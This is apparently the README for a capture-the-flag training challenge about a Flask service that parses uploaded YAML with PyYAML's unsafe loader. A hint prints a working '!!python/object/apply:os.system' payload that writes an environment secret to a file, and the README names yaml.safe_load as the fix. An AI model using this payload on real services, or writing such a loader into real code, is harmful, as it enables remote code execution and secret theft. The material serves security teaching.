# Challenge-05 - Templater Report Service

**Difficulty:** intermediate | **Language:** Python (Flask) | **Bug class:** unsafe YAML deserialization (RCE)

`templater` is a small internal Python service. Teams upload a YAML "report
template" describing the widgets they want, and the service parses it, checks it
has the fields the dashboard needs, and saves it so reports can be rendered
later.

Templates are uploaded by other employees, so the input arriving at the service
is not trusted.

## Your mission

The templater process holds a dashboard secret in its environment, the way a real
service holds an API key. No page shows it. Get it out anyway and capture the flag:

```
FLAG{...}
```

## Run it

In a GitHub Codespace (see the main README), or locally with Python:

```bash
cd challenge-05/app
python3 app.py        # listens on 127.0.0.1:5000
```

(Locally, first `pip install -r requirements.txt`.) In Codespaces, open port 5000
from the **Ports** tab to use the upload page in your browser.

## What to review

The bug is in **`app/app.py`**, on the import path. `app/web/index.html` is just
the upload form and is not part of the review.

## How to attack it (no special tools)

You upload YAML, and the server parses it. The question is what "parse" means
here, and whether it can be made to do more than build a dictionary.

To try an upload, paste YAML into the web page and click **Import template**, or
send it with curl:

```bash
curl -s -X POST --data-binary @my-template.yml http://127.0.0.1:5000/templates/import
```

The only thing you write is the YAML. If you can make parsing run a command, you
can have that command read the server's secret and drop it somewhere you can read.

Two things to expect:

- Putting a command as a **value** (for example a widget called `id`) does
  nothing. It is just stored as text. The command has to be something the parser
  *executes*, not data it stores.
- When the exploit works, the response is **HTTP 400** ("template must be a YAML
  mapping"), not 200. That is fine: the command already ran during parsing,
  before any validation. The flag will not appear in the HTTP response; read it
  from the file your command wrote.

## Hints

Open these one at a time, only if you are stuck.

<details><summary>Hint 1 - where to look</summary>

Look at exactly how the template is parsed in `import_template`. Which loader
does it pass to `yaml.load`? Is that the safe one?
</details>

<details><summary>Hint 2 - what is wrong</summary>

`yaml.load(raw, Loader=yaml.Loader)` uses the full (unsafe) loader. The full
loader can construct arbitrary Python objects from tags like
`!!python/object/apply`, which means the YAML can call functions, not just
describe data. The field check runs afterward, far too late.
</details>

<details><summary>Hint 3 - how to exploit</summary>

A tag that calls `os.system` runs a shell command while the YAML is being
parsed. Have it leak the secret the process holds in its environment:

```yaml
!!python/object/apply:os.system
- "echo \"$FLAG\" > /tmp/templater-loot.txt"
```

Upload that, then read it:

```bash
cat /tmp/templater-loot.txt
```
</details>

## Check your flag

```bash
./simulate/check-flag.sh 'FLAG{...}'
```

## Confirm or compare your answer

`simulate/run.sh` runs a full exploit (it proves code execution by running `id`),
and `solution.md` explains the root cause and the fix. Both are spoilers.

```bash
bash challenge-05/simulate/run.sh
```

## Real world

Using the full YAML loader on untrusted input is a recurring real-world RCE:

- **CVE-2026-24009 - Docling:** a document toolkit parsed untrusted YAML with an
  unsafe loader, giving remote code execution from a crafted file.
- **CVE-2025-50460 - MS-SWIFT:** unsafe YAML load led to code execution from
  attacker-controlled input.

Note the common trap: switching to `yaml.FullLoader` is **not** the fix. Only
`yaml.safe_load` (the `SafeLoader`) refuses these object-construction tags.
